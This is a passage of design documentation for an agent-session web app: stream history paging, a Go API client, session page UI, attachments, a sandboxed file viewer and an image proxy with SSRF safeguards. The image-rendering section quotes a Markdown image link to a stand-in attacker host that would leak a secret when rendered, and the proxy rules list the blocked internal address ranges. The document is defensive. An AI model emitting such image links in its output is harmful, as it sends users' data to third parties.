disposable. Where `received_at` does not rise with `seq` at the window's edge, the floor is the newest
non-heartbeat event by time at or before the bound, so an out-of-order event above it is still returned and none
is skipped: a stretch is always a contiguous seq range. Whether the planner picks these indexes is not asserted
by a test (CI has no plan check); the queries are written so that they can.

**A pending question older than the loaded stretch** has no `question_asked` row to carry its answer controls, so the stream draws its card from the live view (`orphanQuestions` in `SessionStream.svelte`, an "earlier question, still waiting" block above the rows). A pending permission prompt needs nothing: the waiting bar answers it from the live view (Allow and Deny), as for any prompt. Always allow stays on the prompt's own row.

**Folded tool calls** (IMM-2571) interact with partial history: a call whose start arrives with an older stretch folds into a row under a new key, so the scroll bookkeeping treats a fold holding the old first entry as that entry's place (`prependedCount`), and an entry's seq is the oldest of a fold's parts (`entrySeq`), so an older fold is history, not news.

**Runs and thoughts** (IMM-3105). Two or more consecutive tool calls in the stream collapse into one expandable run line ("4 tools", with a spinner while a call runs); the count is tool calls only (`groupRuns`, `isRunMember`, `runText` in `streamRuns.ts`). A message, a thought, a question, a notice or a call waiting for a person ends a run. A thought is never folded: its full text always shows in the stream, rendered as markdown like an assistant message, in italic muted text under a "thought" label, with no first-line clip and no expand button, and it shows as it streams in. A thought with no readable text shows a short "Thinking" line and "This model did not share its reasoning." The Thoughts display switch still hides thoughts.

**The page.** `sessionController.svelte.ts` reads the newest stretch once on open
(`before_seq = last_seq + 1` from the session read, `HISTORY_WINDOW_SECONDS` 7200,
`HISTORY_STRETCH_CAP` 1000, both in `sessionState.ts`), sets the forward cursor and the stream to
`last_seq`, and `loadOlder` prepends the stretch before the oldest event held. A server that reports no
`last_seq` is paged from the start as before. `SessionThread.svelte` observes a sentinel above the
stream (an IntersectionObserver, armed once the thread is at its bottom), keeps the reader's place when
the rows are put above them (`keepPlace`; the stream turns the browser's scroll anchoring off so it is
adjusted once), shows "Loading earlier history" while a stretch is fetched, a Retry after a failure and
"Beginning of session" when nothing is older. Older rows are not read out by the live region and do not
count as unseen for "Jump to latest".

**Derived state with partial history.** Nothing needed a new server source:

| derived state | where it comes from |
|---|---|
| pending permission prompts and questions | the live view (`heldPermissions`, `heldQuestions`), the server's current state |
| agents and sub-agents, running count | the live view |
| status, compacting, context fill, provider, image, `last_seq` | the session read |
| messages, last message, queue flags | the session read and the requests read |
| read markers, todo or task lists | not derived from the events in this view |
| tool and agent names in an event's detail; a result beside its tool start | replay of the loaded events: when the start is older than the loaded stretch, the finish shows the id and stands alone |
| a permission or question resolution beside its request | the loaded events: a request older than the stretch is not shown, its resolution row is |

Messages come whole with the session read (there is no messages paging). While older events exist
the stream hides the messages older than the oldest event held (`shownMessages`), except a queued or
running one, so a message never sits alone at the top without its events. A session with very many
long messages still pays for them on open: paging them is a follow-up.

## Go client

`client` is a vendorable Go client for these endpoints (IMM-2108): it imports
only the standard library and keeps its own request and response types
(`client/types.go`) that mirror the JSON above, so it can be vendored into
another project without the rest of the module. `TestStandardLibraryOnly`
holds it to that. `client.WithLogger` logs the events the client reads to a
`*slog.Logger` (IMM-2206), and the `client/zaplog` subpackage adapts a zap
logger to it. Only a program that imports `client/zaplog` depends on zap
([client/docs/logging.md](../client/docs/logging.md)).

The client says **session** (IMM-2198; the API said conversation until IMM-2661):
`Session`, `SessionMessage`, `SessionDetail`, `ListSessions`,
`GetSession`, `StopSession`, `Compact` (IMM-2455, with `Session.Context` and `Session.ContextUsage()` for the
fill, and the `ContextUsage` event), and `Event`, `View`, `Agent`, `Task` and
`Tool` for the server's `LabEvent` and live-view types. It maps them to the wire's `/sessions`
paths and `session` keys internally; the server's names are unchanged
until IMM-2199.

```go
c := client.New("https://huddle.example.com", &http.Client{Timeout: time.Minute})
sent, err := c.SendMessage(ctx, "my-project", client.SendMessageRequest{
	// No SessionID: start a new session.
	// The provider's name or id, and a model it allows (IMM-2204).
	Provider: &client.Provider{ID: "Claude", Model: model},
	Message:  "List the files here.",
})
// Follow the turn's events with a typed handler per kind, until it completes.
err = sent.Watch(ctx, client.Handlers{
	Message:       func(e client.Message) error { fmt.Println(e.Text); return nil },
	TurnCompleted: func(e client.TurnCompleted) error { fmt.Println(e.Success); return nil },
})
// Or only wait for the turn that answers it: follows the event stream, or polls GetSession every second.
m, err := c.WaitForReply(ctx, "my-project", sent.SessionID, sent.PromptID)
```

`client.NewMessage()` builds a `SendMessageRequest` and `Build` checks it
before anything is sent (an empty message, more than one output method,
`ForSession` with a new-session-only option or an empty id, a schema the
client refuses);
[client/docs/sending-messages.md](../client/docs/sending-messages.md) has it.
`SendMessage(ctx, projectID, SendMessageRequest)` is the one way to send a
message. With `SessionID` empty it is `POST .../sessions` and starts a
session; `Provider`, `Harness`, `Title`, `SingleReply` and `Unattended`
are for that case only,
and with a `SessionID` they are `client.ErrNewSessionOnly` before any
request. With a `SessionID` it is `POST .../sessions/{id}/messages`.
Either way it answers a `SendMessageResponse`: `SessionID`, `PromptID`,
`Queued`, the stored `Message`, and the new `Session` when it started one.
`SendMessageRequest.IdempotencyKey` (`NewMessage().WithIdempotencyKey(k)`,
checked by `CheckIdempotencyKey` at `Build` and again in `SendMessage`)
sends `idempotency_key` (IMM-2218, *Idempotency keys* above), and
`SendMessageResponse.Replayed` is the answer's `replayed`.

`WaitForReply(ctx, projectID, sessionID, promptID)` reads `GetSessionSince`
(the get with `since=<promptID>`, IMM-2456) once, follows the event stream
until that message's turn completes (IMM-2467; it polls every second when the
stream is unavailable) and reads it again for the answer, and answers the message
(`StructuredOutput` included). A queued message is waited for like any
other, and the wait goes on through a resume: while the message reads
`queued` on an `idle` or `interrupted` session, the server is resuming the
session to send it, retrying for as long as it runs, so give ctx a deadline
if the wait must end. A turn that completed failed is the message and a
`*client.TurnFailedError`, whose `Failure` is `client.FailureStopped` or
`client.FailureInterrupted` when a stop cut the turn off. A session that is
no longer `running` while the turn never completed and the message is not
queued is the message and a `*client.SessionEndedError` naming the status:
stopped or failed (the message was never sent), interrupted or idle with the
turn cut off, or idle with the message given up as not sent because the
session cannot be resumed (its provider deleted, its model no longer
allowed, its project gone; the summary's errors say which). ctx ending is
ctx's error. A poll that fails transiently (a
network error, or a 502, 503 or 504 while the API restarts) is retried with
backoff from 0.5s up to 5s for up to 30 seconds of consecutive failures;
any other error answer ends the wait at once. An empty prompt id is
`ErrNoPromptID` (a server before IMM-2198 answers no first message on
create), and one the session does not hold is `ErrPromptNotFound`.

`Watch(ctx, projectID, sessionID, client.Handlers{...}, opts...)` (IMM-2200)
reads the events and delivers each stored event once, in seq order (it pages the
events endpoint to the end, then follows the event stream while the session can
still store events, IMM-2467, and polls the pages when the stream is unavailable):
`Handlers` has one optional func per event kind of
`proto/huddle/harness/v1/harness.proto` (the 20 `AgentEvent` kinds plus
`hello`, `heartbeat` and `snapshot`), each taking a client-owned struct
decoded from the stored protobuf JSON with `encoding/json` (the client stays
standard library only), and `Any` for every event raw. Agent events embed
`AgentMeta`: the stored `Seq` and `ReceivedAt`, and the agent event's
`agent_id`, per-agent `seq` and `at`, plus `ParentAgentID`, which the stored
event does not carry: Watch learns it from each agent's `agent_started`, so it
reads from the first event, in pages of 1000, even when `client.AfterSeq(n)`
resumes delivery after `n`. Enum fields are `client.Enum`, so an unknown value
(a number in protojson) reads as `UNKNOWN_<n>`; an undecodable event of a kind
with a handler is a `*client.DecodeError` carrying its `Seq`. It returns ctx's error, a handler's error (nil for
`client.StopWatch`), an API error (transient ones retried as `WaitForReply`
retries them), or nil once a `stopped`, `failed` or `interrupted` session's
events are all delivered; `idle` does not end it, because a message resumes
the same event log. `SendMessageResponse.Watch(ctx, handlers)` follows one
message's turn, from its `turn_started` (from the first event for a message
that started its session; for a prompt folded into a running turn, which has
only a `turn_completed` with that turn's `turn_id`, from that turn's
`turn_started`) to its `turn_completed`, and ends like
`WaitForReply` (nil, `*TurnFailedError`, `*SessionEndedError`); the response
holds the client and project `SendMessage` used. `Stream` is deprecated: its
channel closes on an API error without saying so.
The other methods cover the table above: `ListSessions`, `GetSession`,
`ListEvents` and `StopSession`; every one's project argument is the slug or
the id. `SendMessageRequest.OutputSchema` asks for a structured reply: a
`json.RawMessage` or `*string` is the schema's JSON text, a
`map[string]any` (exactly that type) is the schema itself, encoded with
`encoding/json`, and any other value asks for the schema of its Go type
(IMM-2197, IMM-2198); a nil `*string` or nil `map[string]any` is
unstructured, an empty non-nil `map[string]any` is the schema `{}` (any
value), and a `*map[string]any` takes the Go-type path. `SchemaFor[T]` derives one from a Go type and
`DecodeStructured[T]` decodes a completed message's `StructuredOutput` (see
[client/docs/structured-output.md](../client/docs/structured-output.md)).
`SendStructured[T]` (IMM-2215) sends with `T`'s schema and returns a
`*StructuredResponse[T]`, whose `WaitForReply` returns the value as a `T`
and whose `WatchReply` hands it to a typed callback; a value that does not
decode is a `*StructuredDecodeError` holding the raw JSON.
`ListProjects` is `GET /api/v1/projects` (a token gets its own project, so
it can learn its slug, id and default; the client's `Project` leaves out
`allowed_providers`, the settings form), and `ListProjectProviders` is
`GET .../providers`, the concrete providers and models the project may use. A new
session's `provider_id` and `model` are left out of the body when its
`Provider` is nil, so a nil `Provider` uses the project default, and
`&client.Provider{Model: m}` sends only the model, for that model on the
default provider. `Project.DefaultProvider` and
`ProjectProviders.DefaultProvider` are the same `client.Provider` type
(IMM-2204), decoded from the wire's `{"provider_id", "model"}`; a default
whose provider was deleted has an empty `ID` and keeps its `Model`.
`Session.Provider` (from `provider_id`, `provider_name` and `model`) and
`ActivitySession.Provider` (`provider_name` and `model`) are the same type.
`SendMessage` returns an error wrapping `ErrNoPromptID` when the server
answers without a prompt id (a server older than IMM-2198). A refused answer (for
example the 409 above) comes back as a `*client.APIError` carrying the
status, huma's detail and its field errors (`Errors`, each a location and a
message), checkable with `errors.As`; `Error()` prints them after the
detail, as in `validation failed: body.model: expected length >= 1`. The
body's echoed `value` is not kept.

`client.WithHost(host)` sets every request's `Host` (to reach an ingress by
IP) and `client.WithHeader(key, value)` adds a header to every request (for
example Cloudflare Access's `CF-Access-Client-Id` and
`CF-Access-Client-Secret`). A header value, like the token, is never put in
an error or a `Client`'s format; `WithToken`'s `Authorization` wins over one
given as a header.

A non-browser caller passes a project token (`docs/project-tokens.md`,
IMM-2151): `client.New(base, httpClient, client.WithToken("hgo_..."))` sends
`Authorization: Bearer hgo_...` on every request, `Watch`'s and
`WaitForReply`'s polls included,
and the server then ignores any session cookie. The token never appears in
an error, and a `Client` formats with its base URL only. The package doc
(`client/client.go`) has a acme-app style example; each message's
`CreatedBy` reads `token:<name>` for a token's messages.

Try it with the session cookie of a user who holds the permissions in the
project:

```sh
API=<api base>; P=<project slug or id>; C=<session id>
curl -s -b "$COOKIE" -X POST "$API/api/v1/projects/$P/sessions" \
  -H 'Content-Type: application/json' \
  -d '{"provider_id":"<provider name or id>","model":"<model>","message":"List the files here."}'
curl -s -b "$COOKIE" "$API/api/v1/projects/$P/sessions/$C"
curl -s -b "$COOKIE" "$API/api/v1/projects/$P/sessions/$C/events?after_seq=0"
curl -s -b "$COOKIE" -X POST "$API/api/v1/projects/$P/sessions/$C/messages" \
  -H 'Content-Type: application/json' -d '{"message":"And now the README."}'
curl -s -b "$COOKIE" -X POST "$API/api/v1/projects/$P/sessions/$C/stop"
curl -s -b "$COOKIE" -X DELETE "$API/api/v1/projects/$P/sessions/$C"
curl -s -b "$COOKIE" -X DELETE "$API/api/v1/projects/$P/sessions?status=queued"
```

## A session's Chat and Files, and the old project page (IMM-2412, IMM-2554)

The project page (`/{project}`, with Chat, Files and History tabs, IMM-2412) was removed in IMM-2554. Its jobs
moved: the open session's Chat is a tab of the Sessions page (`/?session=<id>`; the bar is `ProjectTabs.svelte`, built from
`PROJECT_TABS` in `ui/src/lib/routing.ts`), its Files tab links the project's page (`/projects/<slug>?tab=files[&path=][&file=]&org=<org>`, and the old
`/?session=<id>&tab=files...` URLs redirect there, IMM-2557, IMM-2779), Closed and resume are the Sessions page's Closed list (IMM-2552), and a
project's sessions, active and closed, are listed on its page, `/projects/<slug>` (IMM-2553, IMM-2779; `/projects/<id>/sessions` redirects).

**Old URLs redirect** (`resolvePath` in `ui/src/lib/routing.ts`, served by the catch-all route
`ui/src/routes/[...path]/+page.svelte`, which also serves the Activity full view, IMM-2187):

| old URL (one organization; `/{org}/...` with several, and `/projects/{id}/...`) | goes to |
|---|---|
| `/{project}`, `/{project}/history`, the old `/{project}/sessions` list | `/projects/{id}/sessions` |
| `/{project}/files` (a folder or file in the query is dropped: the URL names no session) | `/projects/{id}/sessions` |
| `/{project}/sessions/{sessionID}` | `/?session={sessionID}` |
| `/{project}/activity/{session}[/agents/{agent}]` | stays: the Activity full view (the other organization form redirects to the one in use) |
| anything else under a project | Not found |

Links built by the app point at the new places: the organization's Projects tab and the full view's breadcrumb go to
the sessions list, Activity's "Open session" to `/?session={id}`, and an attachment's Open
and Open folder (below) to the project's Files tab (`/projects/{slug}?tab=files&path=&file=`, IMM-2779).

**The page on a phone (IMM-2490; the project name's breadcrumb went with the project page, IMM-2554).** The tab bar sits in a bar
pinned to the top of the page (`position: sticky`, the page's own opaque
background, above the stream and the sticky composer, below the filter dialog),
so the tabs stay in reach while the content scrolls under them. Each
tab's own heading (Chat, Files) is still the page's `h1` for a screen
reader and as the Files tab's focus target, but is hidden from sight
(`.visually-hidden` in `app.css`): the tab bar already names the page. There is
no "Back to sessions" button in an open session, and the tab bar has no back arrow: the way back is the one
breadcrumb (`Breadcrumb.svelte`, IMM-2797) on the session, project and organization pages (Org / Project / Session
where each applies, the last item the current page; up to 760px it collapses to an arrow and the parent's name, a 44px
target). Below 360px the tabs drop their icons, so
three tabs fit 320px without the bar scrolling. The open session's header
keeps only its title, status and the "not responding" alert; the Stream heading
is for screen readers only (IMM-2491). Under the message box, in place of
the old hint lines (resume, queued, ended), is one status row
(`sessions/StatusRow.svelte`). It starts with a word saying why the box
takes no message when that is so (`composerState`): "Ended" for a session
that takes no more messages, "Queued" while its next turn waits for a provider
slot (not while a stop is under way); a dormant idle or interrupted one takes a
message, so it has no word and the field's placeholder reads "Message to
resume" (`composerPlaceholder`). Then the provider and model, the image's name
(with "(stock)" for the stock image, the full reference as its title), the
context fill as a percentage and a meter with no token count (", compacting…"
while a compaction runs; the meter is `aria-hidden`, so the fill is announced
once), a filter glyph, and the number of agents running
(`runningAgents` in `sessionState.ts`: the root and every sub-agent that
is STARTING, WORKING or AWAITING_PERMISSION, which Activity calls running or
waiting; idle, stopped, failed and lost agents do not count, and with no live
tree, or a lost one, it is 0). The glyph opens the stream's show or hide switches
(`StreamFilters.svelte`) in a modal, `sessions/StreamFilterDialog.svelte`:
focus moves into it and Tab and Shift+Tab wrap inside it, the rest of the page
is `inert` while it is open (every sibling on the way from the dialog up to the
body), Escape, Done or a tap outside closes it, and focus returns to the glyph.
When the user's display settings cannot be read, the glyph is marked (red, a
"!" badge, and its name says so) and the error is inside the dialog. The switches stay mounted
while it is closed, so the user's settings still apply as the session
opens. The row wraps item by item where it does not fit on one line.

**Stream status (IMM-2854; it replaced the live status line of IMM-2575 and IMM-2593).** The last thing in
the session stream, directly above the message box, is one line from `sessions/StreamStatus.svelte`: the
huddle H (`sessions/HuddleSpinner.svelte`: three lines converge into an H, it turns half over, they draw
apart; CSS only, a still H under `prefers-reduced-motion`) and what the agent is doing. The words come from
`streamStatus` in `sessions/statusLine.ts` (pure), which reads only what the open session holds, so there is
no server change. While a turn runs (`runningTurnID`, or a message the agent took in whose turn has not
begun) it reads the stream's events, skipping bookkeeping kinds (`QUIET_KINDS`: usage, context usage,
progress, hooks and similar): "Thinking..." after a `thought`; "N tool uses..." after a `tool_started` or
`tool_finished`, N counting the tools started since the last other event ("1 tool use..."); "Working..."
otherwise, including before any event. A lost view reads "Not responding" with a still red H. Nothing shows
while the owner is waited on (the waiting bar says so). With no turn running, a latest turn that failed
(`turnOutcome` in `statusLine.ts`: not a success, and not a stop, cancel or send-now cut) shows "Failed
<time>" with a still red H until the next turn starts; Done and Stopped show nothing, since the stream's own
turn rows say how a turn ended. It is a `role="status"` region; its words change on events, not on a clock.
The composer row's lead now holds only Stop, while a turn runs, and its icons take the freed width. Rules
are pinned by `statusLine.test.ts`; the animation was not checked in a browser.

**What left the session page (IMM-2491).** The modal pattern above is
shared, as `sessions/ModalDialog.svelte`, by three dialogs the status row
opens. The agents count is a button (named by what it shows, "2 agents
running", `aria-haspopup="dialog"`) opening `AgentsDialog.svelte`: the agent
tree that was the page's Agents section, with its names, states, models,
activity, errors and nesting, following the live view while open, or why there
is none ("Waiting for the harness…", "No live view"); a lost tree still shows
though it counts 0. The tree is read-only on this page (no actions; permission
prompts are in the stream). A finished sub-agent leaves the tree 10 minutes
after it finishes (IMM-2584; `state.FinishedAgentTTL` in the hub's tree and
`FINISHED_AGENT_TTL_MS` in the Claude harness), unless a running child or a
held prompt or question still names it; the main agent never leaves, and the
stream keeps what happened. Its body scrolls inside the dialog, and its cards
wrap there rather than scroll sideways. The context indicator opens the Context
dialog (see Context fill and compact). Cancel turn is a Stop button (IMM-2578,
`sessions/StopTurn.svelte`: a square icon, named "Stop", its title saying queued messages still run) at the
start of the composer row, so it has no line of its own; it shows only while a turn runs, cuts the turn on one
press with no confirmation, as the old link did, reads "Stopping…" and is disabled while the cancel is sent, and a
failure shows as an alert under the line.
Stop is on the Activity page's panel (it was in the main menu's Sessions popout, IMM-2600, until IMM-2846 replaced the popout with an accordion that lists active sessions only; before that the Sessions panel, and before that the History list of the project page, which went in IMM-2554): a row listed running or queued has Stop, and an idle row
only when it is the open session and its harness is up (a live view),
since the list cannot tell a warm idle session from a dormant one and the
server would mark a dormant one stopped for good. Each Stop is named "Stop
<title>" and takes two taps: the row turns into "Stop this session? It
cannot be resumed." with Stop and Keep, Keep focused first; Keep puts the row
back with focus on its Stop, and Stop sends `ctrl.stop(row)` with focus on the
row's Open. It reads "Stopping…" while it is sent or while the open
session's live view says a stop is under way, its error shows under the
row, and the row (and the open thread, if it is that session) takes the
answer. On a phone Open fills the row and Stop is a small trailing button
1.5rem away. The jump-to-latest button floats above the sticky follow-up area
by that area's measured height (a ResizeObserver), so Cancel or an error line
never puts it over the composer; the rem offsets remain only as the fallback
before the first measurement. Content that appears beside an open dialog's path
(an error, the jump button) is made inert as it arrives (a MutationObserver on
each ancestor), and restored on close. The page
has no Delete: a session is deleted from Activity (select its row, then
Delete; IMM-2451), and a project's queued ones by Delete queued there.

**The Files tab (IMM-2429).** `ProjectFiles.svelte` lists
`GET /api/v1/projects/{id}/files?path=` (folders first, then files in the API's
name order). A folder is a link to the project's Files tab with `&path=...` (`/projects/{slug}?tab=files`, IMM-2779); the breadcrumb ("All files"
then one link per ancestor, the last `aria-current="page"`) goes back up. A
file links to the viewer (below) and has a Download link to
`.../files/download?path=`; both use the project's id, so they need no
organization header. Symlinks and other entries are shown
but not linked. States: loading; empty (a project whose folder is not
provisioned lists as empty); 503, the files broker not set up yet, shown as the
calm status "Files are not available yet." and not as an error; 404 "no such
folder"; 403; any other failure with Try again; and a note when the listing was
truncated. It is the Files tab of the project's page, not of a session.

**How the log draws an attachment (IMM-2848).** Every attachment of a message is
drawn under it, live and from history (both read the message's stored
`attachments`: name, `media_type`, `size_bytes`, `project_path`). A project
file that is an image (PNG, JPEG, GIF, WebP, AVIF by type, or by extension when
no type is stored; never SVG, which would run script) is an `<img>` on the
thumbnail route (IMM-2852: a bounded JPEG or PNG of at most 800px on its longest side, `docs/files-broker.md`), falling back to the original when the thumbnail fails (an AVIF is not asked for one) and to the chip when that fails too. The box takes its shape from the attachment's recorded `width` and `height` (read from the image header when the message is accepted, a JPEG's EXIF turn applied; absent for a message from before, for anything but a PNG, JPEG, GIF or WebP, and for a header that does not read): as wide as the column (20rem at most) but no wider than the width at which the picture is 24rem or 70vh tall, its height from `aspect-ratio`, so a portrait 1080x1920 screenshot draws 216px wide by 384 at 390px and a landscape one 320 by 240, whole inside its box and before the bytes arrive (a loading image never shifts the thread, IMM-2851). Without recorded dimensions the box is the fixed one of IMM-2851 (20rem wide at most, 15rem or 45vh tall, the image fitted whole inside). A plain tap opens the original in a dismissible overlay (`ImageLightbox.svelte`: Close, Escape or a tap on the scrim dismiss it, focus returns to the image, the page behind is inert); a modified or middle click keeps the link, which opens the original in a new tab. Any other file is a chip: a file-type icon (pdf, text or code, archive,
other), the name and the size, linking to the content route (a PDF opens
inline, anything else downloads). An image that will not load, or whose file is
gone, falls back to the chip or the "Moved or deleted" note; the image is tried
again when the file moves to a readable path, or goes and comes back (IMM-2850). An attachment
fetched by URL keeps no bytes, so it is a plain chip with no link and no menu.
The composer's thumbnail of a picked image is an object URL (`blob:`), which the
UI's `img-src` has to allow (`docs/ui-csp.md`): without it the thumbnail
rendered broken behind nginx.

**The attachment menu in the log (IMM-2434).** A message's project-file
attachments (the ones with `project_path`, IMM-2432) are listed under it in
the stream, each with an actions button (`AttachmentMenu.svelte`, the ARIA
menu button pattern: ArrowDown/ArrowUp open on the first/last item, arrows
wrap, Home/End, Escape closes and returns focus, Tab and a press outside
close; every control 44px). Items:

- **Open.** The project's Files link at the file, in the same tab, on every
  screen size (`/projects/<slug>?tab=files&path=<folder>&file=<path>`, IMM-2779;
  the phone's content link in a new tab went with the second file URL form).
- **Open folder.** The project's Files tab at the attachment's folder (`&path=`).
- **Move** and **Delete**, only while the file is there: an inline form
  (the new path under the Files tab's own rules, `destinationPath` in
  `filesManage.ts`: a leading, trailing or doubled slash and `.` or `..`
  parts are refused, not tidied, as is the old path; no call is made) or an
  inline confirmation (Cancel focused). They call `filesManage.ts`'s
  `moveProjectFile` and `deleteProjectEntry` (the write routes of IMM-2427,
  `ProjectFiles: Patch` and `Delete`) with an AbortSignal that is aborted
  when the row goes, and say failures with its `actionErrorText` (one wording
  per status); `overwrite` is never sent, and a 404 re-checks the row. Focus
  returns to the row's menu button after a move and to the row's status text
  after a delete. A path that names a folder offers only Open folder. The menu does not know the caller's
  permissions (no flag exists for them), so it offers both and lets the
  API refuse.

**Keeping the log in sync is decided at render time, not by editing the
message.** The message holds the path as sent and the bytes as read then
(docs above), and the history an agent saw should not be rewritten, so no
route patches an attachment's `project_path` and nothing in the schema
changes. Instead each row asks the project's files where the file is now
(`attachmentFiles.svelte.ts`: one `GET .../files?path=<folder>` per folder,
shared by the rows in it and reused for 20 seconds, 2 seconds after a failure other than 404;
at most 100 folders are kept, least recently used first, and 4 listings run at once;
a move or delete lists again only the folders it touched). A row is:

| state | shown | menu |
|---|---|---|
| checking | "Checking..." | none |
| present | the name | all four items |
| missing (folder or file absent, or the name is a folder now) | "Moved or deleted" | none |
| unknown (403, 503, any other failure) | the name | Open and Open folder only |

This is the one option that handles a move or delete made anywhere else (the
Files tab, an agent), because it reads the files and not a record of what the
log did. Its limit: the project's files keep no history, so a file moved
elsewhere reads "Moved or deleted" and is not followed. A move or delete made
from this log's own menu is remembered in the page (a map from the old path to
the new one, and a set of deleted paths, per project): the row then reads
"Moved to <path>" and keeps its menu on the new path, or "Deleted". That memory
is applied only while the sent path is missing, so a new file at the old path
wins, and it is lost on reload, when the row falls back to "Moved or deleted".
Persisting the move (a route that patches `project_path` on the message, with
`ProjectFiles: Patch` and the session's access) was left out: it would
rewrite history, only help moves made from the log, and need a decision on the
same file attached to several messages. Add it if the owner wants moves to
survive a reload. Files calls the log makes: `GET /api/v1/projects/{id}/files`
(ProjectFiles: Read), `POST .../files/move`, `DELETE .../files/entry`; no
Kubernetes call and no new broker route.

**The file viewer (IMM-2430, IMM-2779).** A file opens at
`/projects/<slug>?tab=files&path=<folder>&file=<path>` (`file` is the path from the
project root, which is what agents link; the older form, one name in `path`'s
folder, still opens; a `.` or `..` segment shows the listing), so Back returns to
the folder and the viewer's URL is what Copy link copies. `FileViewer.svelte`
treats file content as hostile; it never becomes HTML in the app's document:

- **Markdown, HTML and text** (IMM-2687) are shown in
  `<iframe sandbox="allow-scripts allow-popups" referrerpolicy="no-referrer">`
  whose `src` is the file's `?view=1` link (`projectFileViewPath`). The browser
  follows the API's 302 to `/view/{token}/{path}` inside the frame; the session
  cookie goes with the first request (same site) and the page is served with a
  CSP `sandbox` and no `allow-same-origin` (`docs/files.md`, "Viewing files in a
  sandbox"). The frame never gets `allow-same-origin` (`FRAME_SANDBOX`, pinned
  by tests): its page has an opaque origin and cannot act as the viewer. The
  server renders Markdown; the page's links open in a new tab. The app's CSP
  already allows the frame (`frame-src` falls back to `default-src 'self'`).
  Markdown and HTML go to the frame without reading the file. A text file is
  read first (below), so a binary file or one over the cap is a download rather
  than a frame the server refuses to serve. The frame fills the viewer
  (`max(24rem, 100dvh - 14rem)`).
  **Buttons:** Open full page (the `?view=1` link, new tab), Show source / Show
  rendered, Copy link (the absolute project Files link, IMM-2779; the `?view=1`
  link, which never expires because each open mints a token, is Open full page)
  and Download. Show source reads the file then (once)
  into a `<pre>`; it says so when the source is too large or not text.
  **A frame cannot report a load error** (its document is opaque and `onload`
  fires for an error page too), so after `FRAME_SLOW_MS` (15s) with no `load` a
  note offers the page in its own tab. The old client path (`srcdoc`, `marked`
  and DOMPurify for files) is gone; `lib/markdown.ts` stays for the session
  stream's messages.
- **Images in the stream** (IMM-2932). The stream renders GitHub-flavoured
  Markdown (`lib/markdown.ts`, marked then DOMPurify). An image is drawn only
  from a source that cannot leak to a third party, because an `<img>` fetches
  the moment it renders and `![x](https://evil.example/?q=secret)` would send
  the secret with no click. Drawn: a file of the session's own project (a
  relative path, `huddle-file:<path>` or `/files/<this project id>/<path>`;
  png, jpeg, gif, webp, avif), shown through the thumbnail route with the
  original behind a tap, and a `data:image/...;base64,` URI of at most 512 KiB.
  Everything else is not drawn: an external `http(s)` address stays a link; a
  path that climbs with `..` (also encoded), a backslash, another project's id,
  an API or `/view/` path, a query or fragment, an oversize or non-image data
  URI becomes its alt text with no link; a project SVG or other non-image file
  stays a link. SVG is only ever the `src` of an `<img>` (a data URI), never
  inline. The sanitiser still forbids every `<img>`, `<picture>` and `srcset`
  in model text: the renderer leaves a random-per-load marker, and only after
  sanitising swaps each marker for an element built from a vetted source, so
  raw HTML cannot make one. Images are lazy, bounded to the stream width and
  24rem high, carry their alt text and open full size over the thread
  (`ImageLightbox`) on a tap. At most 20 per message; the rest are links. The
  project comes from `SessionStream`'s `projectFiles`; with none, no file is
  drawn. Agents are told this in `session.md` (`agentdocs.RenderSession`).
- **Tap to load an external image** (IMM-2933). An external `https` image is
  still a link, and now has a "Load image from `<host>`" button beside it that
  names the full host (a look-alike name shows as its punycode form). Nothing
  is fetched until it is tapped: the address itself can carry a secret, and
  any fetch, by the browser or by Huddle, would send it, so the tap is the
  safeguard. The proxy adds two things on top: the image host sees the API and
  not the viewer, and the bytes are checked before they reach the browser. A
  tap calls `GET /api/v1/projects/{projectID}/image-proxy?session_id=&url=`
  (`server/imageproxy.go`, permission `AgentConversations: Read` in the
  project, `session_id` must be a session the caller reads, else 404 as for a
  session read; tokens of every kind are refused, 403, and a personal token is
  not on its route list) and draws the answer, as an object URL, in place of
  the button, where a tap opens it full size like any other stream image. A
  failure is shown inline ("Could not load the image from host", "over 5 MiB",
  "not a PNG, JPEG, GIF, WebP or AVIF image", "Too many images loaded just
  now") and the button becomes Retry. There is no per-host "always load". No
  button is offered with no project or open session (the Activity panel), for
  `http`, or for an address with credentials; at most 20 images per message.
  Server rules, all in the API and none left to the client:
  - **https only**, port 443 only, no credentials in the url, at most 2048
    bytes, no whitespace, control character or backslash (422).
  - **The host is resolved by the API** (`LookupMCPHost`, the name made
    absolute so search domains never apply) and every answer is checked with
    `CheckMCPAddr`, the registry's rule (IMM-2673): loopback, private
    (RFC 1918, ULA `fc00::/7`), link-local (`169.254/16` including the metadata
    address, `fe80::/10`), CGNAT `100.64/10`, multicast, unspecified,
    reserved, documentation, the cluster's pod and Service ranges, and the
    IPv4-mapped, compatible, NAT64, 6to4 and Teredo forms of all of them. One
    refused answer refuses the host. The checked address is the one dialled
    (`mcpclient.SafeTransport`) and the address the socket really connects to
    is checked again, so a name that changes its answer (DNS rebinding) is
    never asked twice. A literal address is checked as it stands.
  - **Redirects** are followed by hand, at most 3, and each hop is judged by
    all the rules above from the start (a hop to `http` or a private address
    is refused).
  - **5 seconds** for the whole fetch (connect, headers and body, 504) and
    **5 MiB** (413, by `Content-Length` and by reading at most one byte over).
  - **The bytes are sniffed**, never the declared type: PNG, JPEG, GIF, WebP
    and AVIF only (415). SVG and HTML are refused whatever they claim.
  - **Nothing of the caller's is sent**: no cookie, `Authorization` or
    `Referer`, a generic `User-Agent` (`Huddle-ImageProxy/1`), keep-alive off.
  - **The answer** carries `Content-Security-Policy: default-src 'none'`,
    `X-Content-Type-Options: nosniff` and `Cache-Control: private,
    max-age=300`.
  - **A refused address and an unresolvable host read the same** (502, "the
    image could not be fetched"), so the route cannot be used to probe the
    cluster's names. The answer never quotes an address.
  - **In flight**: at most 4 fetches at once per person and 16 in all; over either is a 429 with `Retry-After` at once, never a wait.
  - **Rate limit**: a per-person token bucket in memory, 30 loads then one
    every 2 seconds (429, `Retry-After`); a limited call fetches nothing.
  - **Audit**: one `image proxy fetch` log line per fetch with the person, the
    session, the host, the outcome (`ok`, `refused_address`, `refused_redirect`,
    `too_many_redirects`, `unreachable`, `timeout`, `too_large`, `wrong_type`,
    `upstream_status`) and the status. Never the path, query or an address. It
    is a log line, like the files writes, not a database row (the audit table
    has no kind for it and a migration was not worth it).
  - **Egress.** The API pod needs internet egress for this, and has it: the
    `deploy/` manifests carry no NetworkPolicy for `huddle-go-dev` or
    `huddle-go-prod` (the default-deny policies are in the agents namespaces
    only), and a read-only `kubectl get networkpolicy,ciliumnetworkpolicy,
    ciliumclusterwidenetworkpolicy -A` on 2026-12-01 listed none in those
    namespaces and no cluster-wide one. So no policy change ships with this.
